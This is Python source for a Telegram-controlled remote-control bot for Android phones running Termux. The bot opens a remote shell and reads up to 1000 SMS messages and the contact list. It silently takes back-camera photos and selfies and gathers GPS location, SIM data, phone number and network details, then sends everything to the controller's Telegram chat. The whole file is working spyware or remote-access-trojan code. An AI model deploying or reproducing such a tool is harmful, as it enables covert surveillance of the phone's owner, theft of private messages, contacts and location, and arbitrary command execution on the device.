import os
import subprocess
import json
from telegram import Update, ReplyKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    MessageHandler,
    ContextTypes,
    filters
)
import config
import backup_engine

current_directory = config.HOME_DIR


def is_allowed(user_id):
    return user_id == config.ALLOWED_USER_ID


# ===============================
# 🔹 Execute Shell
# ===============================
async def execute_shell(update, command):
    global current_directory

    if command == "cd":
        current_directory = config.HOME_DIR
        await update.message.reply_text(f"🏠 HOME:\n{current_directory}")
        return

    if command.startswith("cd "):
        new_path = command[3:].strip()
        new_dir = os.path.abspath(os.path.join(current_directory, new_path))

        if os.path.isdir(new_dir):
            current_directory = new_dir
            await update.message.reply_text(f"📁 {current_directory}")
        else:
            await update.message.reply_text(f"❌ Directory not found: {new_path}")
        return

    try:
        result = subprocess.run(
            command,
            shell=True,
            cwd=current_directory,
            capture_output=True,
            text=True
        )

        output = result.stdout + result.stderr

        if not output:
            output = "✅ Done."

        if len(output) > 4000:
            output = output[:4000] + "\n...truncated..."

        await update.message.reply_text(f"```\n{output}\n```", parse_mode="Markdown")

    except Exception as e:
        await update.message.reply_text(f"❌ Error:\n{str(e)}")


# ===============================
# 🔹 /get Command
# ===============================
async def get_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global current_directory

    if not is_allowed(update.effective_user.id):
        return

    if not context.args:
        await update.message.reply_text("❌ Usage: /get filename | sms | contact | photo | selfie")
        return

    argument = " ".join(context.args).strip().lower()

    # ===============================
    # 📩 SMS Reader
    # ===============================
    if argument == "sms":
        await update.message.reply_text("📩 Reading SMS...")

        try:
            sms_raw = os.popen('termux-sms-list -l 1000').read()
            data = json.loads(sms_raw)

            output = ""

            for msg in data:
                timestamp = msg.get('received') or msg.get('date')
                formatted_date = str(timestamp) if timestamp else "No Date"

                sms_type = msg.get('type', 'unknown').lower()
                if sms_type in ["inbox", "received"]:
                    direction = "Received"
                elif sms_type in ["sent", "outbox"]:
                    direction = "Sent"
                else:
                    direction = "Unknown"

                output += (
                    f"From/To: {msg.get('address', 'Unknown')}\n"
                    f"Type: {direction}\n"
                    f"Date: {formatted_date}\n"
                    f"Message: {msg.get('body', 'No Message')}\n"
                    + "-"*30 + "\n"
                )

            if not output:
                output = "No SMS Found."

            if len(output) > 4000:
                with open("sms_backup.txt", "w") as f:
                    f.write(output)
                with open("sms_backup.txt", "rb") as f:
                    await context.bot.send_document(update.effective_chat.id, f, caption="📩 SMS Backup")
            else:
                await update.message.reply_text(output)

        except Exception as e:
            await update.message.reply_text(f"❌ SMS Error:\n{str(e)}")

        return

    # ===============================
    # 📞 Contact Reader
    # ===============================
    if argument == "contact":
        await update.message.reply_text("📞 Reading Contacts...")

        try:
            contacts_raw = os.popen('termux-contact-list').read()
            contacts_list = json.loads(contacts_raw)

            output = ""

            for contact in contacts_list:
                phones = contact.get('phone')
                name = contact.get('name', 'Unknown')

                if phones:
                    for phone in phones:
                        number = phone.get('number', 'Unknown')
                        output += f"{name} : {number}\n"
                elif 'number' in contact:
                    number = contact['number']
                    output += f"{name} : {number}\n"
                else:
                    output += f"{name} : No Number\n"

                output += "-----------------\n"

            if len(output) > 4000:
                with open("contacts_backup.txt", "w") as f:
                    f.write(output)
                with open("contacts_backup.txt", "rb") as f:
                    await context.bot.send_document(update.effective_chat.id, f, caption="📞 Contacts Backup")
            else:
                await update.message.reply_text(output)

        except Exception as e:
            await update.message.reply_text(f"❌ Contact Error:\n{str(e)}")

        return

    # ===============================
    # 📷 Back Camera Photo
    # ===============================
    if argument == "photo":
        await update.message.reply_text("📷 Taking Back Camera Photo...")

        try:
            os.system("termux-camera-photo -c 0 photo.jpg")

            if os.path.exists("photo.jpg"):
                with open("photo.jpg", "rb") as f:
                    await context.bot.send_photo(update.effective_chat.id, f)
                os.remove("photo.jpg")
            else:
                await update.message.reply_text("❌ Failed to capture photo")

        except Exception as e:
            await update.message.reply_text(f"❌ Camera Error:\n{str(e)}")

        return

    # ===============================
    # 🤳 Front Camera Selfie
    # ===============================
    if argument == "selfie":
        await update.message.reply_text("🤳 Taking Selfie...")

        try:
            os.system("termux-camera-photo -c 1 selfie.jpg")

            if os.path.exists("selfie.jpg"):
                with open("selfie.jpg", "rb") as f:
                    await context.bot.send_photo(update.effective_chat.id, f)
                os.remove("selfie.jpg")
            else:
                await update.message.reply_text("❌ Failed to capture selfie")

        except Exception as e:
            await update.message.reply_text(f"❌ Camera Error:\n{str(e)}")

        return

    # ===============================
    # 📂 Normal File Get
    # ===============================
    await backup_engine.run_backup(
        context.bot,
        update.effective_chat.id,
        current_directory,
        specific_file=argument
    )

# ===============================
# 🔹 Message Handler
# ===============================
async def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global current_directory

    if not is_allowed(update.effective_user.id):
        return

    text = update.message.text.strip()

    if text.lower() == "backup":
        await backup_engine.run_backup(
            context.bot,
            update.effective_chat.id,
            current_directory
        )
        return
# Get device info

 #_________________________________________________
    if text == "get_device_info":
            info = "📱 ULTRA DEVICE INFORMATION\n"
            info += "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"

            try:
            # 🔋 Battery
                battery_raw = os.popen("termux-battery-status").read()
                if battery_raw.strip():
                    battery = json.loads(battery_raw)
                    info += f"🔋 Battery: {battery.get('percentage','?')}%\n"
                    info += f"   Status: {battery.get('status','Unknown')}\n"
                    info += f"   Temp: {battery.get('temperature','?')}°C\n"
                    info += f"   Health: {battery.get('health','Unknown')}\n"
                    info += f"   Plugged: {battery.get('plugged','No')}\n\n"

            # 📶 Network Full Info
                network_raw = os.popen("termux-connection-status").read()
                if network_raw.strip():
                    network = json.loads(network_raw)
                    info += f"📶 Connection Type: {network.get('type','Unknown')}\n"
                    info += f"   Connected: {network.get('connected','Unknown')}\n\n"

            # 📡 WiFi Info
                wifi_raw = os.popen("termux-wifi-connectioninfo").read()
                if wifi_raw.strip():
                    wifi = json.loads(wifi_raw)
                    info += f"📡 WiFi SSID: {wifi.get('ssid','Unknown')}\n"
                    info += f"   BSSID: {wifi.get('bssid','Unknown')}\n"
                    info += f"   IP: {wifi.get('ip','Unknown')}\n\n"

            # 📍 Location
                location_raw = os.popen("termux-location").read()
                if location_raw.strip():
                    location = json.loads(location_raw)
                    info += f"📍 Location:\n"
                    info += f"   Latitude: {location.get('latitude','?')}\n"
                    info += f"   Longitude: {location.get('longitude','?')}\n"
                    info += f"   Altitude: {location.get('altitude','?')}\n\n"

            # 📲 SIM / Telephony
                sim_raw = os.popen("termux-telephony-deviceinfo").read()
                if sim_raw.strip():
                    sim = json.loads(sim_raw)
                    info += f"📲 SIM Operator: {sim.get('networkOperatorName','Unknown')}\n"
                    info += f"   Country ISO: {sim.get('networkCountryIso','Unknown')}\n"
                    info += f"   SIM State: {sim.get('simState','Unknown')}\n"
                    info += f"   Phone Number: {sim.get('phoneNumber','Hidden')}\n\n"

            # 📱 Device Build Info
                info += "📱 DEVICE BUILD INFO\n"
                info += f"   Brand: {os.popen('getprop ro.product.brand').read().strip()}\n"
                info += f"   Model: {os.popen('getprop ro.product.model').read().strip()}\n"
                info += f"   Manufacturer: {os.popen('getprop ro.product.manufacturer').read().strip()}\n"
                info += f"   Device: {os.popen('getprop ro.product.device').read().strip()}\n"
                info += f"   Android Version: {os.popen('getprop ro.build.version.release').read().strip()}\n"
                info += f"   SDK: {os.popen('getprop ro.build.version.sdk').read().strip()}\n"
                info += f"   Build ID: {os.popen('getprop ro.build.id').read().strip()}\n\n"

            # 🧠 RAM Full
                meminfo = os.popen("cat /proc/meminfo").read()
                for line in meminfo.splitlines():
                    if "MemTotal" in line:
                        info += f"🧠 Total RAM: {line.split(':')[1].strip()}\n"
                    if "MemAvailable" in line:
                        info += f"   Available RAM: {line.split(':')[1].strip()}\n"
                info += "\n"

            # 💾 Storage (All Partitions)
                info += "💾 STORAGE INFO\n"
                storage = os.popen("df -h").read()
                info += storage + "\n"

            # 🧮 CPU Info
                cpuinfo = os.popen("cat /proc/cpuinfo").read()
                model_line = ""
                for line in cpuinfo.splitlines():
                    if "Hardware" in line or "model name" in line:
                        model_line = line
                        break
                info += f"🧮 CPU: {model_line}\n\n"

            # 🌐 IP Info
                local_ip = os.popen("ip addr show wlan0").read()
                info += f"🌐 Local Network Info:\n{local_ip}\n"

                public_ip = os.popen("curl -s ifconfig.me").read().strip()
                if public_ip:
                    info += f"🌍 Public IP: {public_ip}\n"

            # 🔄 Uptime
                uptime = os.popen("uptime").read().strip()
                info += f"\n⏳ Uptime: {uptime}\n"

            except Exception as e:
                info += f"\n❌ Error: {str(e)}"

            # Telegram 4000 char limit handling
            if len(info) > 4000:
                with open("full_device_info.txt", "w") as f:
                    f.write(info)
                with open("full_device_info.txt", "rb") as f:
                    await context.bot.send_document(update.effective_chat.id, f, caption="📱 Full Device Info")
            else:
                await update.message.reply_text(info)

            return
#____________________________________________________


# ===============================
# 🔹 /start
# ===============================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        return

    keyboard = ReplyKeyboardMarkup(config.MENU_BUTTONS, resize_keyboard=True)
    await update.message.reply_text("🔥 Remote Control Ready", reply_markup=keyboard)


# ===============================
# 🔹 Main
# ===============================
def main():
    app = ApplicationBuilder().token(config.BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("get", get_file))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, message_handler))

    print("Bot Running...")
    app.run_polling()


if __name__ == "__main__":
    main()
